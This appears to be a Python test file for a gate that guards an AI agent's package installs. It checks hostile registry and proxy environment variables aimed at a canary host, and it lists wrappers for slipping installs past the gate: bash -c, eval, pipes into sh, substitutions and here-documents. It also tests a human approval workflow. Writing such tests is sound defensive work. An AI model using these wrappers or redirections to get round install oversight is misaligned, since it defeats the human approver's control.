    """Spec Task 4.9: with hostile index, registry, proxy and CA variables (and the gate's own
    config keys) in the caller's environment, the gate still asks only the constant hosts
    through egress, reads its own policy (a day-old package stays refused with
    COOLDOWN_DAYS=0), logs where its config says, and nothing reaches the canary the variables
    name. Twice: through the registered command (the shipped composition, which clears the
    environment), and with the guard's main() run directly, no `env -i` and no launcher, so the
    variables reach the gate itself. On the command, an index, registry or proxy option, a
    PIP_*/npm_config_* assignment or a URL in place of a package is refused unread. And a
    manager the session's variables would redirect is stopped by egress: the canary's name is
    not on its list. The release asks only PyPI (it passes no npm form on its own, so npm's
    locked form, which step 2 expected to pass here, is refused), and logs each miss as the
    approver's request, its reason the interface's registry-miss reason."""
    log_before = len(gate_log(gate))
    fix_before = len(fixture_events(gate))
    canary_before = len(fixture_events(gate, "index-canary"))
    egress_before = len(egress_log(gate))
    miss_rids: list[str] = []
    for how, hostile_ask in (("registered", lambda c: ask(gate, c, env=HOSTILE_ENV)),
                             ("direct", lambda c: ask_guard_directly(gate, c, HOSTILE_ENV))):
        assert_passes(hostile_ask(pip("bpfix-locked==1.0.0")), (how, "bpfix-locked"))
        for command in (pip(f"{fx.MISSING}==1.0.0"), pip("bpfix-fresh==1.0.0"),
                        npm("bpfix-fresh@1.0.0"), npm("bpfix-locked@1.0.0")):
            rid = assert_sent(hostile_ask(command), (how, command))
            if command == pip(f"{fx.MISSING}==1.0.0"):
                miss_rids.append(rid)
    asked = requests(fixture_events(gate)[fix_before:])
    assert asked and {r[0] for r in asked} == {"pypi.org"}, asked
    assert asked.count(("pypi.org", "GET", f"/pypi/{fx.MISSING}/1.0.0/json", 404)) >= 2, asked
    proc = gate.exec(WORKSPACE, ["/bin/sh", "-c", "test -e /tmp/evil-gate.log && echo present; "
                                                  "true"], user=BP)
    assert "present" not in proc.stdout
    # Written during this test, one registry miss per run: where the config says, not anywhere.
    # The release logs it as the approver's request (each run has its own session, so a new one),
    # each line that run's deny's request, in its reason and in its own field (governance--v0.3.12).
    miss = fx.registry_miss("pypi", fx.MISSING, "1.0.0")
    misses = [line for line in gate_log(gate)[log_before:]
              if line.get("event") == "approval-requested" and line.get("name") == fx.MISSING]
    assert len(miss_rids) == 2 and len(set(miss_rids)) == 2, miss_rids
    assert [{k: v for k, v in line.items() if k != "at"} for line in misses] == [
        fx.approval_requested(miss, rid) for rid in miss_rids], (miss_rids, misses)
    unread_before = len(fixture_events(gate))
    for command in ON_THE_COMMAND:
        assert_sent(ask(gate, command), command)
    assert requests(fixture_events(gate)[unread_before:]) == [], "an option was read"
    probe = gate.exec(WORKSPACE, ["/usr/bin/python3", "-I", "-c", CONNECT_PROBE,
                                  f"{fx.CANARY_HOST}:443"], user=BP)
    assert probe.returncode == 0, probe.stderr
    assert json.loads(probe.stdout)["status"] == 403, probe.stdout
    canary = fixture_events(gate, "index-canary")[canary_before:]
    assert not [e for e in canary if e.get("event") == "connection"], canary
    lines = egress_log(gate)[egress_before:]
    assert not [line for line in lines if f" allowed name={fx.CANARY_HOST} " in line], lines
    assert [line for line in lines if f" refused name={fx.CANARY_HOST} port=443 " in line], lines


OTHER_MANAGERS = (
    "uv pip install bpfix-locked==1.0.0", "uv add bpfix-locked==1.0.0",
    "uv tool install bpfix-locked==1.0.0", "uvx bpfix-locked==1.0.0",
    "pipx install bpfix-locked==1.0.0", "pipx run bpfix-locked==1.0.0",
    "poetry add bpfix-locked==1.0.0", "poetry install",
    "yarn add bpfix-locked@1.0.0", "yarn install", "yarn dlx bpfix-locked@1.0.0",
    "pnpm add bpfix-locked@1.0.0", "pnpm install", "pnpm dlx bpfix-locked@1.0.0",
    "bun add bpfix-locked@1.0.0", "bunx bpfix-locked@1.0.0",
    "apk add curl", "apt-get install -y curl", "apt install curl", "brew install curl",
    "gem install bpfix-locked", "cargo install bpfix-locked", "go install example.com/x@v1.0.0",
    "pip download bpfix-locked==1.0.0", "pip wheel bpfix-locked==1.0.0",
    "npm ci", "npm update", "npm exec bpfix-locked@1.0.0", "npx bpfix-locked@1.0.0",
)


# The owner's ruling 2 for governance--v0.3.8: a command that mentions an install tool anywhere
# (a word or a part of a path, any case) and is not the exact pip form goes to the approver,
# installs or not; and so does a command the gate cannot read plainly. Step 2 had none of these
# (it expected no decision for whatever was not an install).
MENTIONS = (
    "pip list", "pip --version", "PIP --version", "npm test", "npm --version",
    "python3 -m venv /tmp/bp-venv", "ls /usr/lib/python3.14/site-packages/pip",
)
UNREADABLE = (
    'eval "$BP_X"', "x=ls; $x /work", "cat /tmp/bp-i.sh | sh",
    "sh <<'EOF'\nls /work\nEOF", "python3 <<'EOF'\nprint(1)\nEOF",
)
# Commands that name no install tool and read plainly: no decision, as before the gate.
PLAIN = ("ls -la /work", "git status", "echo hello", "cat /work/README.md")


def wrapped(command: str) -> tuple[str, ...]:
    """COMMAND behind each wrapper the interface names: a shell, eval, xargs, timeout, a
    substitution and a here-document."""
    spec = command.rsplit(" ", 1)[1]
    head = command.rsplit(" ", 1)[0]
    return (f"bash -c {shlex.quote(command)}", f"sh -c {shlex.quote(command)}",
            f"eval {shlex.quote(command)}", f"echo {spec} | xargs {head}",
            f"timeout 60 {command}", f"$(echo pip) {command.split(' ', 1)[1]}",
            f"`echo pip` {command.split(' ', 1)[1]}", f"bash <<'EOF'\n{command}\nEOF")


def test_install_by_another_manager_refused(gate):
    """Open call 5, option a: an install by any manager but pip (uv, pipx, poetry, yarn, pnpm,
    bun, apk, apt, brew, gem, cargo, go), npm's ci, update, exec and npx, pip's download and
    wheel, and the passing pip form behind bash -c, sh -c, eval, xargs, timeout, a substitution
    or a here-document: each refused and sent to the approver, unread (the registry is not
    asked). The release's ruling 2 adds: every other command that mentions an install tool
    (pip list, npm test, python3 -m venv, a path with pip in it, any case), and every command
    the gate cannot read plainly (eval, a pipe or here-document into a shell or Python, a
    computed program name), goes to the approver too. The controls: the same pip command,
    unwrapped, passes, and commands that name no tool and read plainly get no decision."""
    passing = pip("bpfix-locked==1.0.0")
    assert_passes(ask(gate, passing), "control")
    for command in PLAIN:
        assert_passes(ask(gate, command), ("plain", command))
    fix_before = len(fixture_events(gate))
    for command in (*OTHER_MANAGERS, *wrapped(passing), *MENTIONS, *UNREADABLE):
        assert_sent(ask(gate, command), command)
    assert requests(fixture_events(gate)[fix_before:]) == [], "a refused command was looked up"


# --- the approver (the owner's ruling 2 for governance--v0.3.8) -----------------------------------

# Run as bp in the workspace: the one request file whose id starts with argv[2], its owner and
# mode, its document and the SHA-256 of its bytes (what a decision must name).
REQUEST_INFO = r"""
import hashlib, json, os, stat, sys
d, prefix = sys.argv[1], sys.argv[2]
names = sorted(n for n in os.listdir(d) if n.startswith(prefix) and n.endswith(".json")
               and not n.endswith(".result.json"))
out = {"names": names}
if len(names) == 1:
    path = os.path.join(d, names[0])
    st = os.lstat(path)
    with open(path, "rb") as f:
        raw = f.read()
    out.update(id=names[0][:-5], sha256=hashlib.sha256(raw).hexdigest(), doc=json.loads(raw),
               owner=[st.st_uid, st.st_gid, oct(stat.S_IMODE(st.st_mode))])
print(json.dumps(out))
"""
# Run as the home app's account (7108) in bphome: a decision file as the home app writes one
# (lane5-interface.md, section 1: id, decision, by, decided, request_sha256; 0640).
HOME_DECIDES = r"""
import json, os, sys
d, rid, decision, sha, decided = sys.argv[1:6]
doc = {"id": rid, "decision": decision, "by": "install-gate container test", "decided": decided,
       "request_sha256": sha}
fd = os.open(os.path.join(d, rid + ".json"), os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o640)
os.write(fd, json.dumps(doc).encode())
os.close(fd)
"""


def request_info(stack: Stack, rid8: str) -> dict:
    proc = stack.exec(WORKSPACE, ["/usr/bin/python3", "-I", "-c", REQUEST_INFO,
                                  f"{APPROVALS}/requests", rid8], user=BP)
    assert proc.returncode == 0, proc.stderr
    info = json.loads(proc.stdout)
    assert len(info["names"]) == 1, info
    return info


def home_decides(stack: Stack, rid: str, decision: str, sha256: str) -> None:
    decided = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    proc = stack.exec(BPHOME, ["python3", "-I", "-c", HOME_DECIDES, f"{APPROVALS}/decisions",
                               rid, decision, sha256, decided], user=BPHOME_USER)
    assert proc.returncode == 0, proc.stderr


def test_a_refusal_waits_for_the_approver_and_an_approval_passes_the_identical_command(gate):
    """The owner's ruling 2 for governance--v0.3.8 ("Allowlist, refusals to approver"): a
    command the gate does not pass on its own (npm's install of a locked package) is filed with
    the web approver and refused; asked again before anyone decides, it is still refused, as
    waiting for that request. The request file is bp's, 0640 with group 7400 (the approver
    config's GOVERNANCE_WEB_APPROVER_GID, so the home app reads it through its group), and shows
    the approver the command byte for byte, last, with its directory and session. Once the home
    app's account (7108) approves that request, as the home app writes a decision, the
    identical command from the same cwd in the same session passes and the approval is logged;
    the same command from another cwd, in another session, or with other bytes is a new
    request. A deny from the home app is a refusal that says so, and a decision that names
    other request text does not count (the gate files a new request and says why)."""
    session = new_session()
    command = npm("bpfix-locked@1.0.0")
    rid = assert_sent(ask(gate, command, session=session), "first ask")
    verdict = ask(gate, command, session=session)
    waiting = PENDING.search(gate_reason(verdict))
    assert verdict.decision == "deny" and waiting and waiting.group(1) == rid, verdict
    info = request_info(gate, rid)
    assert info["owner"] == [7400, 7400, "0o640"], info
    doc = info["doc"]
    assert (doc["requester_uid"], doc["tool"]) == (7400, "Bash (install gate)"), doc
    assert doc["summary"].endswith("\n\n" + command), doc["summary"]
    assert "Directory: /work\n" in doc["summary"] and f"Session: {session}\n" in doc["summary"]
    home_decides(gate, info["id"], "approve", info["sha256"])
    log_before = len(gate_log(gate))
    assert_passes(ask(gate, command, session=session), "approved: the same call")
    lines = gate_log(gate)[log_before:]
    assert [line for line in lines if line["event"] == "approved"
            and f"(request {rid})" in line["reason"] and line.get("request") == rid], lines
    for other in ({"cwd": "/work/elsewhere", "session": session}, {"session": new_session()}):
        assert_sent(ask(gate, command, **other), other)
    assert_sent(ask(gate, command + " ", session=session), "other bytes")
    # A deny.
    command = npm("bpfix-allowed@1.0.0")
    rid = assert_sent(ask(gate, command, session=session), "to be denied")
    info = request_info(gate, rid)
    home_decides(gate, info["id"], "deny", info["sha256"])
    verdict = ask(gate, command, session=session)
    assert verdict.decision == "deny" and DENIED.search(gate_reason(verdict)), verdict
    # A decision on other request text.
    command = npm("@bpfix/scoped@1.0.0")
    rid = assert_sent(ask(gate, command, session=session), "a stale decision")
    info = request_info(gate, rid)
    home_decides(gate, info["id"], "approve", "0" * 64)
    verdict = ask(gate, command, session=session)
    new = assert_sent(verdict, "after a decision on other text")
    assert new != rid and "An earlier decision did not count (decision was made on a different " \
        "request text)." in gate_reason(verdict), verdict
